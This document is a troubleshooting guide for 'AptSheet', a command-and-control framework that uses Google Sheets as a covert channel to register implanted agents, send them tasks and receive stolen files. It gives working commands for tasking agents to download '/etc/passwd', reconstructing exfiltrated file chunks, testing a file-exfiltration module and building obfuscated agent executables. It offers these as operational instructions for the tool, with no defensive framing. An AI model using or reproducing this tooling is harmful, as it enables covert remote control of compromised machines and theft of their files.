# Troubleshooting Guide

Common issues and solutions for AptSheet C2 framework.

---

## 🔴 Error: "Request had insufficient authentication scopes" (403)

### Symptom
```
[!] API error: APIError: [403]: Request had insufficient authentication scopes.
```

### Root Cause
The service account doesn't have permission to access the Google Sheet.

### Solution

**Step 1: Run diagnostic script**
```bash
python3 diagnose.py
```

This will tell you exactly what's wrong.

**Step 2: Fix permissions**

#### Option A: Share the Sheet with Service Account

1. Open your master sheet:
   ```
   https://docs.google.com/spreadsheets/d/1hI8dd_Mkn0d90uzi0cP_ih3D7IbrbK5P8cDNoxKfZ4U/edit
   ```

2. Click **Share** button (top right)

3. Add the service account email with **Editor** permission:
   - Find email in your `keys/agent_service_account.json`:
     ```json
     {
       "client_email": "aptsheet-agent@PROJECT.iam.gserviceaccount.com"
     }
     ```
   - Copy this email
   - Paste in Share dialog
   - Set role to **Editor**
   - Uncheck "Notify people" (it's a service account)
   - Click **Share**

4. Repeat for C2 service account email from `keys/c2_service_account.json`

#### Option B: Enable Google Sheets API

1. Go to: https://console.cloud.google.com/apis/library/sheets.googleapis.com

2. Select your GCP project

3. Click **ENABLE**

4. Wait 1-2 minutes for propagation

#### Option C: Re-create Service Account Keys

1. Go to: https://console.cloud.google.com/iam-admin/serviceaccounts

2. Find your service accounts

3. Click on each → **Keys** tab

4. Click **Add Key** → **Create new key**

5. Select **JSON**

6. Download and save to `keys/` directory

7. Update paths in `common/config.py` if needed

### Verify Fix

```bash
python3 diagnose.py
# Should show: ✅ Connection successful!
```

---

## 🔴 Error: "No module named 'server.agent_session'" or "No module named 'agent.registration'"

### Symptom
```
ModuleNotFoundError: No module named 'server.agent_session'; 'server' is not a package
```

### Root Cause
Running Python files directly instead of using launcher scripts.

### Solution

**Always use the correct method:**

```bash
# ✅ CORRECT - Use launcher for agent
python3 run_agent.py

# ✅ CORRECT - Run from project root
python3 server/cli.py list

# ❌ WRONG - Don't run from inside directories
cd server
python3 cli.py  # Will fail!
```

**If you must run from inside a directory:**
```bash
# Set PYTHONPATH first
export PYTHONPATH=/path/to/aptsheet:$PYTHONPATH
cd server
python3 cli.py
```

---

## 🔴 Error: Sheet Not Found (404)

### Symptom
```
[!] API error: APIError: [404]: Requested entity was not found.
```

### Root Cause
1. Wrong sheet ID
2. Service account doesn't have access
3. Sheet was deleted

### Solution

**Step 1: Verify sheet exists**

Open in browser:
```
https://docs.google.com/spreadsheets/d/YOUR_SHEET_ID/edit
```

**Step 2: Check sheet ID**

The sheet ID is the long string in the URL:
```
https://docs.google.com/spreadsheets/d/1hI8dd_Mkn0d90uzi0cP_ih3D7IbrbK5P8cDNoxKfZ4U/edit
                                        ↑ THIS IS THE SHEET ID ↑
```

**Step 3: Update config**

Edit `common/config.py`:
```python
MASTER_SHEET_ID = 'YOUR_ACTUAL_SHEET_ID'
```

**Step 4: Share with service account**

Follow steps in "insufficient authentication scopes" section above.

---

## 🔴 Error: Agent Won't Register

### Symptom
Agent runs but doesn't appear in `python3 server/cli.py list`

### Diagnosis

**Check agent logs:**
```bash
python3 run_agent.py
# Look for errors in output
```

**Check C2 can see master sheet:**
```bash
python3 server/cli.py list
# Should show message, not error
```

**Run diagnostic:**
```bash
python3 diagnose.py
```

### Common Causes

1. **Agent credentials wrong**
   - Check `keys/agent_service_account.json` exists
   - Verify JSON is valid
   - Check service account email has Editor access to sheet

2. **Master sheet ID wrong**
   - Verify in `common/config.py`
   - Must match actual sheet ID

3. **Network issues**
   - Agent can't reach `sheets.googleapis.com`
   - Check firewall/proxy settings

4. **API quota exceeded**
   - Wait a few minutes
   - Google Sheets API has rate limits

---

## 🔴 Error: Tasks Not Executing

### Symptom
Tasks created but agent doesn't execute them.

### Diagnosis

**Check agent is polling:**
```bash
# Agent output should show:
[*] Polling for tasks...
[♥] Heartbeat sent
```

**Check task was created:**
```bash
python3 server/cli.py show AGENT_ID
# Look under "Recent Tasks"
```

**Check agent's task tab in Google Sheets:**
1. Get agent's sheet ID from `python3 server/cli.py show AGENT_ID`
2. Open: `https://docs.google.com/spreadsheets/d/AGENT_SHEET_ID/edit`
3. Go to **Tasks** tab
4. Verify task is there with Status = "pending"

### Solutions

1. **Wait for next poll**
   - Agent polls every 30 seconds
   - Be patient!

2. **Check agent logs for errors**
   ```bash
   python3 run_agent.py
   # Watch for error messages
   ```

3. **Verify task arguments**
   ```bash
   # Some commands need arguments
   python3 server/cli.py task AGENT_ID download /etc/passwd  # ✅
   python3 server/cli.py task AGENT_ID download               # ❌ missing path
   ```

---

## 🔴 Error: File Reconstruction Fails

### Symptom
```bash
python3 server/cli.py retrieve
# Shows: [!] Reconstruction failed
```

### Causes

1. **Not all chunks uploaded**
   - Agent still uploading
   - Network interrupted during upload

2. **Chunks out of order**
   - Usually not an issue (auto-sorted)

3. **Session ID mismatch**
   - Chunks have different session IDs

### Solution

**Check raw data:**
```bash
python3 -c "
from common.config import C2_CREDENTIALS
from common.sheet_manager import AgentSheetManager
sheet_mgr = AgentSheetManager(C2_CREDENTIALS, 'AGENT_SHEET_ID')
data = sheet_mgr.get_exfil_data()
for d in data:
    print(f'Session: {d.get(\"Session_ID\")}, Chunk: {d.get(\"Chunk_Index\")}/{d.get(\"Total_Chunks\")}')
"
```

**Manually trigger reconstruction:**
```bash
python3 server/cli.py retrieve --agent AGENT_ID
```

---

## 🔴 Error: Import errors when building

### Symptom
```
PyInstaller can't find module 'agent.registration'
```

### Solution

The builder has been updated with explicit hidden imports. Update to latest version:

```bash
# Pull latest code
git pull

# Or verify builder/compiler.py has hidden imports
grep -A 20 "hidden_imports = \[" builder/compiler.py
# Should show agent.*, common.* modules
```

---

## 🔴 Error: Built agent won't run

### Symptom
Double-click executable, nothing happens or immediate crash.

### Diagnosis

**Run from terminal to see errors:**
```bash
# Windows
cd build_output\dist
agent_windows_x64_*.exe

# Linux/Mac
cd build_output/dist
./agent_*
```

### Common Causes

1. **Missing credentials**
   - Built agents need embedded config
   - Build with: `--master-sheet YOUR_ID`

2. **Wrong platform**
   - Built Windows agent on Linux? Won't work.
   - Build on target platform or cross-compile carefully

3. **Missing dependencies**
   - Check hidden imports in `builder/compiler.py`
   - Rebuild with: `--obfuscation 1` (faster debugging)

---

## 🔴 Error: Web UI won't start

### Symptom
```bash
python3 server/web_ui.py
# Error: Flask not installed
```

### Solution

```bash
pip install Flask
# Or
pip install -r requirements.txt
```

---

## 🛠️ General Debugging

### Enable Verbose Logging

Edit `common/sheet_manager.py`:
```python
# Add at top of _connect() method:
import logging
logging.basicConfig(level=logging.DEBUG)
```

### Test Individual Components

```bash
# Test credentials
python3 -c "from common.sheet_manager import MasterSheetManager; from common.config import C2_CREDENTIALS, MASTER_SHEET_ID; m = MasterSheetManager(C2_CREDENTIALS, MASTER_SHEET_ID); print('OK')"

# Test agent registration
python3 -c "from agent.registration import AgentRegistration; r = AgentRegistration(); print(r.register())"

# Test file exfiltration
python3 -c "from agent.exfiltration import FileExfiltrator; f = FileExfiltrator('SHEET_ID'); print(f.exfiltrate_file('/tmp/test.txt'))"
```

### Check Google Sheets Directly

1. Open master sheet in browser
2. Verify structure:
   - Sheet1 has headers: Agent_ID, Sheet_ID, Hostname, OS, etc.
   - Registered agents appear as rows

3. Open agent sheet:
   - **Exfiltration** tab: File data chunks
   - **Tasks** tab: Commands from C2
   - **Heartbeat** tab: Status updates

---

## 📋 Quick Diagnostic Checklist

Run through this list when things don't work:

- [ ] Ran `python3 diagnose.py` and fixed all errors
- [ ] Service account emails added to master sheet with Editor permission
- [ ] Google Sheets API enabled in GCP project
- [ ] Using correct launcher scripts (`run_agent.py`, not `agent/agent.py`)
- [ ] Master sheet ID is correct in `common/config.py`
- [ ] Credential files exist in `keys/` directory
- [ ] Credential JSON files are valid (not corrupted)
- [ ] Network allows connections to `sheets.googleapis.com`
- [ ] Waited 30+ seconds for agent to poll after creating task

---

## 🆘 Still Having Issues?

### Run Full Diagnostic

```bash
python3 diagnose.py > diagnostic_output.txt 2>&1
cat diagnostic_output.txt
```

### Check Configuration

```bash
# Show current config
python3 -c "
from common.config import *
print(f'Master Sheet: {MASTER_SHEET_ID}')
print(f'Agent Creds: {AGENT_CREDENTIALS}')
print(f'C2 Creds: {C2_CREDENTIALS}')
print(f'Scopes: {SCOPES}')
"
```

### Verify Google Cloud Setup

1. **Check project:** https://console.cloud.google.com
2. **Check APIs:** https://console.cloud.google.com/apis/dashboard
   - Google Sheets API should be **ENABLED**
3. **Check service accounts:** https://console.cloud.google.com/iam-admin/serviceaccounts
   - Should have 2 service accounts (agent + C2)
   - Both should have keys (JSON)

---

## 📚 Additional Resources

- [SETUP.md](SETUP.md) - Initial setup guide
- [USAGE.md](USAGE.md) - How to use the framework
- [C2_ARCHITECTURE.md](C2_ARCHITECTURE.md) - Understanding the system
- [ARCHITECTURE_VALIDATION.md](ARCHITECTURE_VALIDATION.md) - System verification

---

**Most Common Issue:** Service account email not added to sheet!

**Quick Fix:**
1. Open sheet: https://docs.google.com/spreadsheets/d/YOUR_SHEET_ID
2. Click **Share**
3. Add email from `keys/*.json` file → `client_email` field
4. Set to **Editor**
5. Click **Share**

✅ Problem solved!
